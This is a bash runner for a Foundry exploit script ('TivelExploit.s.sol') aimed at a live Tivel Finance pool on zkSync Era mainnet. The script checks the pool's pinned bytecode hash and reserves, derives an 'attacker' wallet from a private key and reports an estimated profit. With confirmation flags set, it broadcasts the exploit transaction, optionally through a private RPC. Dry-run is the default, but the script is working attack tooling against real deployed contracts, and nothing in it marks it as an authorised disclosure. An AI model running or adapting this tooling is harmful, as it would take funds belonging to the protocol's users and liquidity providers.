#!/usr/bin/env bash
# EX-195 Tivel Finance — guarded runner (zkSync Era chain id 324).
# DEFAULT: DRY-RUN / simulation only (no --broadcast).
# Broadcast requires explicit --broadcast AND CONFIRM_EXECUTE=yes AND ACK_BELOW_5USD=yes.
# Keys and RPC URLs come from env only; never commit values or key-bearing URLs.
set -euo pipefail

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
MODE="${1:---dry-run}"
: "${RPC_URL:?set RPC_URL (zkSync Era RPC; env only)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never put keys in files)}"
FORGE_BIN="${FORGE_BIN:-forge}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$CHAIN_ID" != "324" ]]; then
  echo "ABORT: RPC chain id is $CHAIN_ID, expected 324 (zkSync Era)" >&2
  exit 3
fi

POOL=0x761b63F5800B2C1254021E99F3d0193710430048
USDC=0x3355df6D4c9C3035724Fd0e3914dE96A5a83aaf4
WETH=0x5AEa5775959fBC2557Cc8789bC1bf90A239D9a91
CODE_LEN=$(( ($(cast code "$POOL" --rpc-url "$RPC_URL" | wc -c) - 3) / 2 ))
if [[ "$CODE_LEN" != "105376" ]]; then
  echo "ABORT: Pool code length $CODE_LEN != 105376" >&2
  exit 4
fi
CODE_HASH="$(cast keccak "$(cast code "$POOL" --rpc-url "$RPC_URL")")"
if [[ "$CODE_HASH" != "0x2b4dbbb64e671dafcace58204a7bc496b3e1bfd09aae64b15b9c26887af47546" ]]; then
  echo "ABORT: Pool code hash changed: $CODE_HASH" >&2
  exit 4
fi
qres=$(cast call "$POOL" "quoteReserve()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
qdebt=$(cast call "$POOL" "quoteInDebt()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
afee=$(cast call "$POOL" "accFee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
apfee=$(cast call "$POOL" "accProtocolFee()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
wd=$(cast call "$POOL" "withdrawingLiquidity()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
avail=$(cast call "$POOL" "availableLiquidity()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
bal=$(cast call "$USDC" "balanceOf(address)(uint256)" "$POOL" --rpc-url "$RPC_URL" | awk '{print $1}')
trad=$(cast call "$POOL" "tradeableBaseToken(address)(bool)" "$WETH" --rpc-url "$RPC_URL" | awk '{print $1}')
if [[ "$qres" != "1000000" || "$qdebt" != "0" || "$afee" != "913897" || "$apfee" != "0" || "$wd" != "0" || "$bal" != "1001897" || "$trad" != "true" ]]; then
  echo "ABORT: live state changed from pinned state (qres=$qres qdebt=$qdebt afee=$afee apfee=$apfee wd=$wd bal=$bal tradeable=$trad)" >&2
  exit 5
fi
if (( avail < 915794 )); then
  echo "ABORT: availableLiquidity $avail < 915794" >&2
  exit 5
fi
GAS_PRICE="$(cast gas-price --rpc-url "$RPC_URL")"
ATTACKER="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "preflight: chain=324 pool=$POOL code_len=$CODE_LEN code_hash=$CODE_HASH free_collateral=915794 USDC attacker=$ATTACKER gasPrice=$GAS_PRICE"
echo "NO-GO NOTE: all-in net at pinned state is ~\$0.63 (< \$5); broadcast requires ACK_BELOW_5USD=yes"

BROADCAST=0
if [[ "$MODE" == "--broadcast" ]]; then BROADCAST=1; fi
if [[ "$BROADCAST" == "1" ]]; then
  if [[ "${CONFIRM_EXECUTE:-}" != "yes" ]]; then echo "ABORT: --broadcast requires CONFIRM_EXECUTE=yes" >&2; exit 6; fi
  if [[ "${ACK_BELOW_5USD:-}" != "yes" ]]; then echo "ABORT: NO-GO guard: set ACK_BELOW_5USD=yes to override \$5 floor" >&2; exit 7; fi
  export EXECUTE_MODE=1
  # Optional private route selection: set PRIVATE_RPC_URL to a private/sequencer RPC.
  if [[ -n "${PRIVATE_RPC_URL:-}" ]]; then RPC_URL="$PRIVATE_RPC_URL"; fi
  echo "LIVE BROADCAST requested on zkSync Era (chain 324)"
  cd "$DIR"
  "$FORGE_BIN" script script/TivelExploit.s.sol:TivelExploitScript --rpc-url "$RPC_URL" --zksync --broadcast -vvvv
else
  export EXECUTE_MODE=0
  echo "DRY-RUN: simulating only, no transaction broadcast (omit --broadcast)"
  cd "$DIR"
  "$FORGE_BIN" script script/TivelExploit.s.sol:TivelExploitScript --rpc-url "$RPC_URL" --zksync -vvvv
fi
